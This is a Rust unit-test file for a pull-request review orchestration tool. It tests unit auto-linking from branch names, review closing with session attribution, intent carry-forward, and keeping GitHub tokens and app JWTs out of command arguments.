    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 3. Zero matching units -> leaves unit and intent omitted.
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/no-unit", false),
        search_units(vec![]),
        apply("start_unit_review", req_id.clone(), plain_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 4. Fork PR (isCrossRepository: true) -> fail-closed: skips unit search and leaves unit omitted.
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/autolink", true),
        apply("start_unit_review", req_id.clone(), plain_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 5. Delegated R7 cap decision + auto-linked branch unit -> q-cap-* ask_question still fires before start_unit_review.
    let dec_key = "dec-cap-autolink";
    let del_key = "rq-del-autolink";
    let intent_key = "int-1";
    let intent_id = obj_id("intent", intent_key);
    let mut r_cap = start_request();
    r_cap["intent"] = intent_id.clone();
    r_cap["again"] = json!(format!("{dec_key}: delegate approved one more round"));
    let valid_decision = json!({
        "kind": "approval_with_reason",
        "basis": "review-cap owner/repo#12\nautolink cap test",
        "intent": intent_id,
        "at": "2026-11-14T09:00:00Z",
        "request": obj_id("request", del_key),
    });
    let valid_delegation = json!({
        "status": "current",
        "kind": "delegation",
        "words_verified": true,
        "route": "intent",
        "intent": intent_id,
    });
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision),
        get_of("request", del_key, valid_delegation),
        pr_with_branch(HEAD, "feat/autolink", false),
        search_units(vec![unit_obj(
            "u-active",
            "running",
            "feat/autolink",
            "owner/repo",
            Some(intent_key),
        )]),
        validate_start_step(expected_params.clone(), true, &[]),
        cap_question_apply(dec_key, intent_key, "owner/repo#12", 3),
        apply("start_unit_review", req_id.clone(), expected_params),
    ]);
    let (v, code) = execute(&mut s, "start", &r_cap).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 6. Exact `branch` match wins over `_key` fallback.
    let exact_params = json!({
        "kind": "packet",
        "head": HEAD,
        "base": BASE,
        "repository": "owner/repo",
        "pull_request": 12,
        "model": "model",
        "effort": "high",
        "prompt": PROMPT,
        "prompt_sha256": ph,
        "unit": obj_id("unit", "u-exact"),
        "intent": obj_id("intent", "int-exact"),
    });
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/rs-merge-audit", false),
        search_units(vec![
            unit_obj(
                "u-exact",
                "running",
                "feat/rs-merge-audit",
                "owner/repo",
                Some("int-exact"),
            ),
            unit_obj(
                "rs-merge-audit",
                "running",
                "unit/rs-merge-audit",
                "owner/repo",
                Some("int-fallback"),
            ),
        ]),
        apply("start_unit_review", req_id.clone(), exact_params),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 7. Ambiguous exact match (>1) fails closed and does NOT fall back to `_key`.
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/rs-merge-audit", false),
        search_units(vec![
            unit_obj(
                "u-exact-1",
                "running",
                "feat/rs-merge-audit",
                "owner/repo",
                Some("int-1"),
            ),
            unit_obj(
                "u-exact-2",
                "accepted",
                "feat/rs-merge-audit",
                "owner/repo",
                Some("int-2"),
            ),
            unit_obj(
                "rs-merge-audit",
                "running",
                "unit/rs-merge-audit",
                "owner/repo",
                Some("int-fallback"),
            ),
        ]),
        apply("start_unit_review", req_id.clone(), plain_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 8. `<prefix>/<unit._key>` fallback matches unique open unit (ignoring merged/dropped/done and other repos).
    let fb_params = json!({
        "kind": "packet",
        "head": HEAD,
        "base": BASE,
        "repository": "owner/repo",
        "pull_request": 12,
        "model": "model",
        "effort": "high",
        "prompt": PROMPT,
        "prompt_sha256": ph,
        "unit": obj_id("unit", "rs-merge-audit"),
        "intent": obj_id("intent", "int-fb"),
    });
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/rs-merge-audit", false),
        search_units(vec![
            unit_obj(
                "rs-merge-audit",
                "running",
                "unit/rs-merge-audit",
                "owner/repo",
                Some("int-fb"),
            ),
            unit_obj(
                "u-other",
                "running",
                "feat/other",
                "owner/repo",
                Some("int-other"),
            ),
        ]),
        apply("start_unit_review", req_id.clone(), fb_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 9. Fallback works when `branch` is absent on the unit.
    let mut no_branch = unit_obj(
        "rs-merge-audit",
        "running",
        "",
        "owner/repo",
        Some("int-fb"),
    );
    no_branch["head"]["fields"]
        .as_object_mut()
        .unwrap()
        .remove("branch");
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "fix/deep/rs-merge-audit", false),
        search_units(vec![no_branch]),
        apply("start_unit_review", req_id.clone(), fb_params),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 10. Merged/dropped/done units are ignored by fallback; fork PRs never trigger fallback.
    for state in ["merged", "dropped", "done"] {
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr_with_branch(HEAD, "feat/rs-merge-audit", false),
            search_units(vec![unit_obj(
                "rs-merge-audit",
                state,
                "unit/rs-merge-audit",
                "owner/repo",
                Some("int-old"),
            )]),
            apply("start_unit_review", req_id.clone(), plain_params.clone()),
        ]);
        let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
        assert_eq!((&v["status"], code), (&json!("started"), 0));
        s.finish();
    }
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/rs-merge-audit", true),
        apply("start_unit_review", req_id.clone(), plain_params.clone()),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();

    // 11. Branch without `/` or empty suffix never matches fallback `_key`.
    for branch in ["rs-merge-audit", "feat/"] {
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr_with_branch(HEAD, branch, false),
            search_units(vec![unit_obj(
                "rs-merge-audit",
                "running",
                "unit/rs-merge-audit",
                "owner/repo",
                Some("int-fb"),
            )]),
            apply("start_unit_review", req_id.clone(), plain_params.clone()),
        ]);
        let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
        assert_eq!((&v["status"], code), (&json!("started"), 0));
        s.finish();
    }

    // 12. Ambiguous fallback (>1 units with same `_key` in matching repo) leaves `unit` omitted.
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr_with_branch(HEAD, "feat/dup-key", false),
        search_units(vec![
            unit_obj("dup-key", "running", "unit/a", "owner/repo", Some("int-1")),
            unit_obj("dup-key", "accepted", "unit/b", "owner/repo", Some("int-2")),
        ]),
        apply("start_unit_review", req_id, plain_params),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!((&v["status"], code), (&json!("started"), 0));
    s.finish();
}

// spec: specs/ap/review.md#R10
#[test]
fn r10_close_auto_carries_unit_from_running_review() {
    let h = hash(VERDICT);
    let unit = id("unit");
    let req_id = format!(
        "rv-close-{}",
        &hash(format!("review\n{h}").as_bytes())[..40]
    );

    // Omitting `unit` or passing `"unit": null` reads the running review and carries its `unit`
    // alongside the caller's `session` (required by close_unit_review's session_required/writer_cannot_review).
    for close_req in [
        json!({"review": id("review"), "report": REPORT, "session": "reviewer-sess-1"}),
        json!({"review": id("review"), "unit": null, "report": REPORT, "session": "reviewer-sess-1"}),
    ] {
        let mut a = apply(
            "close_unit_review",
            req_id.clone(),
            json!({"review": id("review"), "unit": unit, "session": "reviewer-sess-1", "verdict": "accept", "report": REPORT, "report_sha256": h}),
        );
        // Wave 16 16.4: honest top-level session attribution flows from stdin `session`.
        a.body["session"] = json!("reviewer-sess-1");
        let mut s = Script::new(vec![
            get("review", json!({"status": "running", "unit": unit})),
            a,
        ]);
        s.files.insert(REPORT.into(), VERDICT.to_vec());
        let (v, code) = execute(&mut s, "close", &close_req).unwrap();
        assert_eq!(
            (v, code),
            (
                json!({"status": "closed", "verdict": "accept", "report_sha256": h}),
                0
            )
        );
        s.finish();
    }

    // Omitting `session` never fabricates one: `unit` is carried without `session`, so the store refuses `session_required`.
    let mut refused = step(
        "ont",
        "action apply --client lead",
        json!({
            "action_type": "close_unit_review",
            "request_id": req_id,
            "role": "lead",
            "parameters": {"review": id("review"), "unit": unit, "verdict": "accept", "report": REPORT, "report_sha256": h},
        }),
        json!({
            "status": "refused",
            "result": {"criteria": [{"passed": false, "code": "session_required"}]}
        }),
    );
    refused.success = false;
    let mut s = Script::new(vec![
        get("review", json!({"status": "running", "unit": unit})),
        refused,
    ]);
    s.files.insert(REPORT.into(), VERDICT.to_vec());
    let err = execute(
        &mut s,
        "close",
        &json!({"review": id("review"), "report": REPORT}),
    )
    .unwrap_err();
    assert_eq!(err.code, "store_refused");
    assert_eq!(err.detail, json!({"codes": ["session_required"]}));
    s.finish();
}

// spec: specs/ap/review.md#R1
#[test]
fn unitless_carry_forward_carries_intent_and_falls_back_to_request_intent() {
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);
    let ns = json!({"instance": "vps://palantirkc", "account": "root"});
    let prior_intent = json!({"object_type": "intent", "namespace": ns, "native_key": "int-prior"});
    let req_intent = json!({"object_type": "intent", "namespace": ns, "native_key": "int-req"});

    for (tag, has_prior_intent, pass_req_intent, expected_intent) in [
        ("prior-wins", true, true, prior_intent.clone()),
        ("prior-only", true, false, prior_intent.clone()),
        ("req-fallback", false, true, req_intent.clone()),
    ] {
        let repo = TempRepo::new(tag);
        repo.git(&["checkout", "--quiet", "-b", "feat/cf-intent"]);
        repo.write("a.txt", "base a\npr change\n");
        repo.git(&["add", "a.txt"]);
        repo.git(&["commit", "--quiet", "-m", "pr change"]);
        let h1 = repo.rev("HEAD");

        repo.git(&["checkout", "--quiet", "main"]);
        repo.write("b.txt", "base b\nmain move\n");
        repo.git(&["add", "b.txt"]);
        repo.git(&["commit", "--quiet", "-m", "main move"]);
        let b1 = repo.rev("HEAD");
        repo.set_origin("main", &b1);

        repo.git(&["checkout", "--quiet", "feat/cf-intent"]);
        repo.git(&["merge", "--quiet", "--no-edit", "main"]);
        let h2 = repo.rev("HEAD");

        let mut pf = json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "opus",
            "effort": "high",
            "runtime": "claude",
            "family": "anthropic",
            "author_family": "google",
            "session": "sess-prior",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        });
        if has_prior_intent {
            pf["intent"] = prior_intent.clone();
        }
        let prior = review_obj("rev-cfi1", pf);
        let new_id = json!({
            "object_type": "review",
            "namespace": ns,
            "native_key": "rev-cfi2",
        });
        let start_req = format!(
            "rv-carry-start-{}",
            &hash(format!("rev-cfi1\n{h2}").as_bytes())[..40]
        );
        let close_req = format!(
            "rv-carry-close-{}",
            &hash(format!("rev-cfi2\n{report_hash}").as_bytes())[..40]
        );
        let mut start_step = apply(
            "start_unit_review",
            start_req,
            json!({
                "kind": "packet",
                "head": h2,
                "base": b1,
                "repository": "owner/repo",
                "pull_request": 12,
                "model": "opus",
                "effort": "high",
                "runtime": "claude",
                "family": "anthropic",
                "author_family": "google",
                "intent": expected_intent,
                "prompt": PROMPT,
                "prompt_sha256": prompt_hash,
            }),
        );
        start_step.bytes = serde_json::to_vec(&json!({
            "status": "ok",
            "result": {"outcome": "applied", "edits": [{"change": "initial", "id": new_id}]},
        }))
        .unwrap();
        let close_step = apply(
            "close_unit_review",
            close_req,
            json!({
                "review": new_id,
                "verdict": "accept",
                "report": REPORT,
                "report_sha256": report_hash,
                "session": "sess-prior",
            }),
        );
        let mut s = Hybrid::new(vec![
            pr(&h2, "OPEN", "main"),
            search_reviews(vec![prior]),
            start_step,
            close_step,
            status_on(&h2, "success", "review rev-cfi2 accept"),
        ]);
        let mut req = json!({
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h2,
            "base": b1,
            "worktree": repo.path_str(),
            "carry_forward": true,
        });
        if pass_req_intent {
            req["intent"] = req_intent.clone();
        }
        let (v, code) = execute(&mut s, "start", &req).unwrap();
        assert_eq!(code, 0, "{tag}: {v}");
        assert_eq!(v["outcome"], "carried", "{tag}: {v}");
        s.finish();
    }
}

// spec: specs/ap/review.md#R9
// spec: specs/ap/review.md#R10
#[test]
fn r10_dependabot_pr_skips_branch_auto_link() {
    let (repo, base, head) = dependabot_repo("no-autolink");
    let work = Work::new("no-autolink");
    let expected = dep_expected(&base, &head);
    let packet = format!(
        "Review this head\n\n## Dependency changes\n\nPath: {}\nSHA-256: {}\n",
        work.changes(),
        hash(expected.as_bytes())
    );
    let mut pr_view = pr(&head, "OPEN", "main");
    pr_view.argv = vec![
        "pr".into(),
        "view".into(),
        "12".into(),
        "--repo".into(),
        "owner/repo".into(),
        "--json".into(),
        "state,baseRefName,headRefOid,headRefName,isCrossRepository".into(),
    ];
    pr_view.bytes = serde_json::to_vec(&json!({
        "state": "OPEN",
        "baseRefName": "main",
        "headRefOid": head,
        "headRefName": "dependabot/cargo/open-unit",
        "isCrossRepository": false,
    }))
    .unwrap();
    // Script omits `search unit` and expects `start_unit_review` without `unit` or `intent`.
    let mut steps = vec![dep_pr(&head, "OPEN", false)];
    steps.extend(dep_pages(&[dep_commit(&head)]));
    steps.extend([
        search_reviews(vec![]),
        pr_view,
        dep_apply(&work, &head, &packet),
    ]);
    let mut s = dep_sys(&work, steps);
    let (v, code) = execute(&mut s, "start", &dep_request(&work, &repo, &head)).unwrap();
    assert_eq!(code, 0, "{v}");
    s.inner.finish();
}

#[test]
fn review_pr_uses_stage_token_env_and_fails_closed() {
    let token = format!("github_pat_{}", "r".repeat(30));
    let tok_path = "/secrets/owner-repo.token";
    let policy = json!({
        "units": {
            "github": {
                "stage_tokens": { "owner/repo": tok_path }
            }
        }
    });
    let mut pr_view = pr(HEAD, "OPEN", "main");
    pr_view.argv = vec![
        "pr".into(),
        "view".into(),
        "12".into(),
        "--repo".into(),
        "owner/repo".into(),
        "--json".into(),
        "state,baseRefName,headRefOid,headRefName,isCrossRepository".into(),
    ];
    let mut s = Script::new(vec![
        pr_view,
        step(
            "ont",
            "action apply --client lead",
            json!({
                "action_type": "start_unit_review",
                "request_id": format!("rv-start-{}", &hash(format!("example\npacket\n{HEAD}\n{}", hash(b"Review this head\n")).as_bytes())[..40]),
                "role": "lead",
                "parameters": {
                    "kind": "packet",
                    "head": HEAD,
                    "model": "opus",
                    "effort": "high",
                    "prompt": PROMPT,
                    "prompt_sha256": hash(b"Review this head\n"),
                    "family": "anthropic",
                    "repository": "owner/repo",
                    "pull_request": 12,
                    "unit": id("unit"),
                }
            }),
            json!({"status": "ok", "result": {"outcome": "applied", "edits": [{"change": "initial", "id": id("review")}]}}),
        ),
    ])
    .with_policy(&policy);
    s.files
        .insert(tok_path.into(), format!("{token}\n").into_bytes());
    let req = json!({
        "task_dir": TASK,
        "kind": "packet",
        "head": HEAD,
        "model": "opus",
        "effort": "high",
        "prompt": PROMPT,
        "repository": "owner/repo",
        "pull_request": 12,
        "unit": id("unit"),
    });
    let (_, code) = execute(&mut s, "start", &req).unwrap();
    assert_eq!(code, 0);
    assert_eq!(s.env_calls.len(), 1);
    assert_eq!(s.env_calls[0].0, "gh");
    assert_eq!(s.env_calls[0].3, vec![("GH_TOKEN".into(), token.clone())]);
    assert!(!s.env_calls[0].1.iter().any(|w| w.contains(&token)));
    s.finish();

    // Missing token file fails closed with stage_token_unreadable and zero gh calls.
    let mut s_bad = Script::new(vec![]).with_policy(&policy);
    let err = execute(&mut s_bad, "start", &req).unwrap_err();
    assert_eq!(err.code, "stage_token_unreadable");
    assert_eq!(err.detail, json!({"reason": "read"}));
    assert!(s_bad.calls.is_empty());
}

#[test]
fn review_revoke_uses_lead_app_fd3_curl_and_gh_token_env() {
    let stage_token = format!("github_pat_{}", "s".repeat(30));
    let inst_token = format!("ghs_{}", "i".repeat(36));
    let tok_path = "/secrets/owner-repo.token";
    let key_path = "/secrets/app.pem";
    let policy = json!({
        "units": {
            "github": {
                "lead_app": {"id": 424242, "key": key_path},
                "stage_tokens": {"owner/repo": tok_path},
            }
        }
    });
    let sign_script = r#"printf %s "$1" | openssl dgst -sha256 -sign "$2" -binary"#;
    let curl_get = "\
exec 3<<EOF
header = \"Authorization: Bearer $AP_APP_JWT\"
header = \"Accept: application/vnd.github+json\"
EOF
exec curl -sS --fail-with-body -K /dev/fd/3 \"$1\"";
    let curl_post = "\
exec 3<<EOF
header = \"Authorization: Bearer $AP_APP_JWT\"
header = \"Accept: application/vnd.github+json\"
header = \"Content-Type: application/json\"
EOF
exec curl -sS --fail-with-body -K /dev/fd/3 -X POST --data-binary @- \"$1\"";

    let b64 = |bytes: &[u8]| -> String {
        const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let n = chunk
                .iter()
                .enumerate()
                .fold(0u32, |n, (i, b)| n | (u32::from(*b) << (16 - 8 * i)));
            for i in 0..=chunk.len() {
                out.push(A[(n >> (18 - 6 * i)) as usize & 63] as char);
            }
        }
        out
    };
    let signing_input = format!(
        "{}.{}",
        b64(br#"{"alg":"RS256","typ":"JWT"}"#),
        b64(format!(
            r#"{{"iat":{},"exp":{},"iss":"424242"}}"#,
            NOW - 60,
            NOW + 540
        )
        .as_bytes())
    );
    let sig = b"synthetic-sig-bytes";
    let expected_jwt = format!("{signing_input}.{}", b64(sig));

    let mut s = Script::new(vec![
        get("review", review()),
        revoke_apply("wrong report"),
        Step {
            program: "sh",
            argv: vec![
                "-c".into(),
                sign_script.into(),
                "sh".into(),
                signing_input,
                key_path.into(),
            ],
            body: Value::Null,
            bytes: sig.to_vec(),
            success: true,
        },
        Step {
            program: "sh",
            argv: vec![
                "-c".into(),
                curl_get.into(),
                "sh".into(),
                "https://api.github.com/repos/owner/repo/installation".into(),
            ],
            body: Value::Null,
            bytes: serde_json::to_vec(&json!({"id": 77})).unwrap(),
            success: true,
        },
        Step {
            program: "sh",
            argv: vec![
                "-c".into(),
                curl_post.into(),
                "sh".into(),
                "https://api.github.com/app/installations/77/access_tokens".into(),
            ],
            body: json!({"repositories": ["repo"], "permissions": {"statuses": "write"}}),
            bytes: serde_json::to_vec(&json!({"token": inst_token})).unwrap(),
            success: true,
        },
        status("failure", "revoked: wrong report"),
    ])
    .with_policy(&policy);
    s.files
        .insert(tok_path.into(), format!("{stage_token}\n").into_bytes());
    let req = json!({"review": id("review"), "reason": "wrong report"});
    let (v, code) = execute(&mut s, "revoke", &req).unwrap();
    assert_eq!((v, code), (json!({"status": "revoked", "head": HEAD}), 0));
    s.finish();

    // Verify env_calls: 2 fd-3 curl calls with AP_APP_JWT, 1 gh status POST with GH_TOKEN=inst_token.
    assert_eq!(s.env_calls.len(), 3);
    assert_eq!(s.env_calls[0].0, "sh");
    assert_eq!(
        s.env_calls[0].3,
        vec![("AP_APP_JWT".into(), expected_jwt.clone())]
    );
    assert_eq!(s.env_calls[1].0, "sh");
    assert_eq!(
        s.env_calls[1].3,
        vec![("AP_APP_JWT".into(), expected_jwt.clone())]
    );
    assert_eq!(s.env_calls[2].0, "gh");
    assert_eq!(
        s.env_calls[2].3,
        vec![("GH_TOKEN".into(), inst_token.clone())]
    );
    // Zero JWT or token bytes in any argv!
    for (_, argv, _) in &s.calls {
        for w in argv {
            assert!(!w.contains(&expected_jwt));
            assert!(!w.contains(&inst_token));
            assert!(!w.contains(&stage_token));
        }
    }
}
